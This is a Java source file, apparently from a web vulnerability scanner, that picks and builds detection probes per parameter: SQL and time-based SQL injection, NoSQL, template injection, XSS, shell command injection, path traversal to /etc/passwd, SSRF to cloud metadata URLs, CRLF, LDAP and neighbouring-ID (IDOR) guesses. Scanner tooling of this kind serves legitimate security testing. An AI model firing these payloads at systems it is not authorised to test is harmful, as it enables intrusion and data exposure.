package com.omniburp.fuzz;

import com.fasterxml.jackson.databind.node.ArrayNode;
import com.omniburp.collect.ApiRepository;
import com.omniburp.model.ParamLocation;
import com.omniburp.util.Json;
import com.omniburp.util.Text;

import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.regex.Pattern;

/**
 * Small, targeted payload sets chosen per insertion point from its name, value and type. Every payload is a detection probe:
 * none of them writes data, and SQL probes never widen a WHERE clause (no OR conditions), so they are safe on UPDATE / DELETE.
 */
public final class SmartPayloads {
    /** One probe. {@code expect} is response text that proves the injection worked; {@code pair} links true / false conditions. */
    public record Probe(String value, String set, Pattern expect, String pair, boolean truth) {
        static Probe of(String set, String value) {
            return new Probe(value, set, null, null, false);
        }

        static Probe expect(String set, String value, Pattern p) {
            return new Probe(value, set, p, null, false);
        }
    }

    public static final Map<String, String> SETS = new LinkedHashMap<>();

    static {
        SETS.put("sqli", "SQL syntax breakers and true/false condition pairs");
        SETS.put("sqli-time", "Time-based SQL injection (4 s delays)");
        SETS.put("nosqli", "NoSQL operator and expression injection");
        SETS.put("ssti", "Template expressions that evaluate an arithmetic marker");
        SETS.put("xss", "HTML / attribute breakout reflected unencoded");
        SETS.put("cmdi", "Shell metacharacters that echo a computed marker");
        SETS.put("traversal", "Path traversal to well-known system files");
        SETS.put("ssrf", "Internal and cloud metadata URLs");
        SETS.put("redirect", "Open redirect targets");
        SETS.put("crlf", "Header injection through CR LF");
        SETS.put("ldap", "LDAP filter breakers");
        SETS.put("idor", "Neighbouring ids and ids seen in other sessions");
        SETS.put("types", "Type confusion, boundaries and oversized values");
    }

    private static final String PRODUCT = "1788906";   // 1337 * 1338
    private static final Pattern EVALUATED = Pattern.compile("(?<!\\d)" + PRODUCT + "(?!\\d)");
    private static final Pattern PASSWD = Pattern.compile("root:[^:\\n]*:0:0:");
    private static final Pattern WIN_INI = Pattern.compile("(?i)\\[(extensions|fonts|mci extensions)\\]");
    private static final Pattern METADATA = Pattern.compile("ami-id|instance-id|computeMetadata|iam/security-credentials");
    static final String REDIRECT_HOST = "ob-redirect.example";

    private static final Pattern URL_NAME = Pattern.compile("(?i).*(url|uri|link|redirect|return|next|dest|target|callback|webhook|continue|goto|domain|host|site|feed|src|proxy|endpoint).*");
    private static final Pattern FILE_NAME = Pattern.compile("(?i).*(file|path|page|template|tpl|doc|include|dir|folder|attach|download|image|img|load|read|view|layout|theme|lang).*");
    private static final Pattern CMD_NAME = Pattern.compile("(?i).*(cmd|exec|command|ping|host|ip|addr|domain|daemon|process|shell|run|arg|option).*");
    private static final Pattern LDAP_NAME = Pattern.compile("(?i).*(user|uid|cn|dn|login|member|group|ldap).*");

    private SmartPayloads() {}

    public static ArrayNode describe() {
        ArrayNode a = Json.arr();
        SETS.forEach((k, v) -> a.addObject().put("id", k).put("description", v));
        return a;
    }

    /** Sets worth trying on a point, most promising first. */
    public static List<String> choose(InsertionPoint p) {
        String name = p.name.substring(Math.max(p.name.lastIndexOf('/'), p.name.lastIndexOf('#')) + 1);
        String v = Text.nz(p.original);
        Set<String> out = new LinkedHashSet<>();
        if (p.idLike) out.add("idor");
        boolean url = v.matches("(?i)^(https?:)?//.*") || URL_NAME.matcher(name).matches();
        if (url) {
            out.add("ssrf");
            out.add("redirect");
        }
        if (FILE_NAME.matcher(name).matches() || v.matches(".*[\\w-]+\\.[a-zA-Z]{2,5}$") && !url) out.add("traversal");
        if (CMD_NAME.matcher(name).matches()) out.add("cmdi");
        if (p.location != ParamLocation.HEADER) out.add("sqli");
        if (!Text.isInteger(v) && !Text.isUuid(v)) {
            out.add("ssti");
            out.add("xss");
        }
        if (LDAP_NAME.matcher(name).matches() && !Text.isInteger(v)) out.add("ldap");
        if (p.location == ParamLocation.BODY && p.name.startsWith("/")) out.add("nosqli");
        if (p.location == ParamLocation.HEADER || url) out.add("crlf");
        out.add("types");
        return new ArrayList<>(out);
    }

    /** Probes of the given sets for a point; empty sets means {@link #choose}. */
    public static List<Probe> build(InsertionPoint p, List<String> sets, ApiRepository repo) {
        List<Probe> out = new ArrayList<>();
        Set<String> values = new LinkedHashSet<>();
        for (String s : sets == null || sets.isEmpty() ? choose(p) : sets) {
            if (!SETS.containsKey(s)) throw new IllegalArgumentException("Unknown payload set: " + s + " (known: " + String.join(", ", SETS.keySet()) + ")");
            for (Probe x : set(s, p, repo)) if (!x.value().equals(p.original) && values.add(x.value())) out.add(x);
        }
        return out;
    }

    private static List<Probe> set(String set, InsertionPoint p, ApiRepository repo) {
        String o = Text.nz(p.original);
        if (o.length() > 200) o = o.substring(0, 200);
        List<Probe> out = new ArrayList<>();
        switch (set) {
            case "sqli" -> {
                for (String s : List.of("'", "\"", "')", "\\", "'\"`")) out.add(Probe.of(set, o + s));
                if (Text.isInteger(o)) pair(out, set, "numeric", o + " AND 1=1", o + " AND 1=2");
                pair(out, set, "quoted", o + "' AND '1'='1", o + "' AND '1'='2");
                pair(out, set, "comment", o + "' AND 1=1-- -", o + "' AND 1=2-- -");
                if (Text.isInteger(o)) out.add(Probe.of(set, o + "-0"));
            }
            case "sqli-time" -> {
                for (String s : List.of(o + "' AND SLEEP(4)-- -", o + " AND SLEEP(4)", o + "' AND 1=(SELECT 1 FROM PG_SLEEP(4))-- -",
                        o + "'; WAITFOR DELAY '0:0:4'-- -", o + "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',4)-- -")) out.add(Probe.of(set, s));
            }
            case "nosqli" -> {
                for (String s : List.of("{\"$ne\":null}", "{\"$gt\":\"\"}", o + "' && '1'=='1", o + "' && '1'=='2", "[$ne]", o + "\\'")) out.add(Probe.of(set, s));
            }
            case "ssti" -> {
                for (String s : List.of("{{1337*1338}}", "${1337*1338}", "<%= 1337*1338 %>", "#{1337*1338}", "*{1337*1338}", "@(1337*1338)", "{1337*1338}",
                        "{{=1337*1338}}")) out.add(Probe.expect(set, s, EVALUATED));
                out.add(Probe.of(set, "${{<%[%'\"}}%\\."));
            }
            case "xss" -> {
                for (String s : List.of("obx'\"><svg/onload=1>", "obx\" autofocus onfocus=1 x=\"", "</script><obx>", "javascript:obx//")) {
                    out.add(Probe.expect(set, s, Pattern.compile(Pattern.quote(s))));
                }
            }
            case "cmdi" -> {
                for (String s : List.of(";echo ob$((1337*1338))", "|echo ob$((1337*1338))", "$(echo ob$((1337*1338)))", "`echo ob$((1337*1338))`",
                        "&&echo ob$((1337*1338))", "\necho ob$((1337*1338))")) out.add(Probe.expect(set, o + s, Pattern.compile("ob" + PRODUCT)));
                out.add(Probe.expect(set, o + "&set /a 1337*1338", EVALUATED));
            }
            case "traversal" -> {
                for (String s : List.of("../../../../../../../../etc/passwd", "....//....//....//....//....//etc/passwd", "/etc/passwd",
                        "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "../../../../../../etc/passwd\u0000.png", "file:///etc/passwd")) {
                    out.add(Probe.expect(set, s, PASSWD));
                }
                for (String s : List.of("..\\..\\..\\..\\..\\..\\windows\\win.ini", "../../../../../../windows/win.ini", "C:\\Windows\\win.ini")) {
                    out.add(Probe.expect(set, s, WIN_INI));
                }
            }
            case "ssrf" -> {
                out.add(Probe.expect(set, "http://169.254.169.254/latest/meta-data/", METADATA));
                out.add(Probe.expect(set, "http://metadata.google.internal/computeMetadata/v1/", METADATA));
                out.add(Probe.expect(set, "file:///etc/passwd", PASSWD));
                for (String s : List.of("http://127.0.0.1/", "http://localhost:22/", "http://[::1]/", "http://2130706433/", "gopher://127.0.0.1:1/_x")) out.add(Probe.of(set, s));
            }
            case "redirect" -> {
                for (String s : List.of("https://" + REDIRECT_HOST + "/", "//" + REDIRECT_HOST + "/", "/\\" + REDIRECT_HOST, "https:" + REDIRECT_HOST)) out.add(Probe.of(set, s));
            }
            case "crlf" -> {
                for (String s : List.of(o + "\r\nX-Ob-Injected: 1", o + "%0d%0aX-Ob-Injected: 1", o + "\nX-Ob-Injected: 1")) {
                    out.add(Probe.expect(set, s, Pattern.compile("(?im)^X-Ob-Injected: 1")));
                }
            }
            case "ldap" -> {
                for (String s : List.of("*", o + ")(uid=*", "*)(objectClass=*", o + "\\28")) out.add(Probe.of(set, s));
            }
            case "idor" -> ids(out, set, p, o, repo);
            case "types" -> {
                for (String s : List.of("", "null", "true", "0", "-1", "99999999999999999999", "1e309", "NaN", "[]", "{}", "0x10", "\u0000", "%00", "A".repeat(4096))) {
                    out.add(Probe.of(set, s));
                }
            }
            default -> throw new IllegalArgumentException("Unknown payload set: " + set);
        }
        return out;
    }

    private static void pair(List<Probe> out, String set, String id, String yes, String no) {
        out.add(new Probe(yes, set, null, id, true));
        out.add(new Probe(no, set, null, id, false));
    }

    private static void ids(List<Probe> out, String set, InsertionPoint p, String o, ApiRepository repo) {
        Set<String> v = new LinkedHashSet<>();
        if (repo != null) v.addAll(repo.similarValues(o, 20));   // ids other sessions used come first
        if (Text.isInteger(o)) {
            long n = Long.parseLong(o);
            for (long d : new long[]{1, -1, 2, -2, 3, 10, -10, 100, 1000}) if (n + d >= 0) v.add(Long.toString(n + d));
            v.add("1");
            v.add("0");
        } else if (Text.isUuid(o)) {
            char last = o.charAt(o.length() - 1);
            v.add(o.substring(0, o.length() - 1) + (last == '0' ? '1' : '0'));
            v.add("00000000-0000-0000-0000-000000000000");
        } else if (Text.isEmail(o)) {
            v.add("admin" + o.substring(o.indexOf('@')).toLowerCase(Locale.ROOT));
        } else if (o.matches(".*\\d+$")) {
            String head = o.replaceAll("\\d+$", ""), tail = o.substring(head.length());
            if (tail.length() < 15) for (int d : new int[]{1, -1, 2}) {
                long n = Long.parseLong(tail) + d;
                if (n >= 0) v.add(head + String.format("%0" + tail.length() + "d", n));
            }
        }
        v.remove(o);
        for (String s : v) out.add(Probe.of(set, s));
    }
}
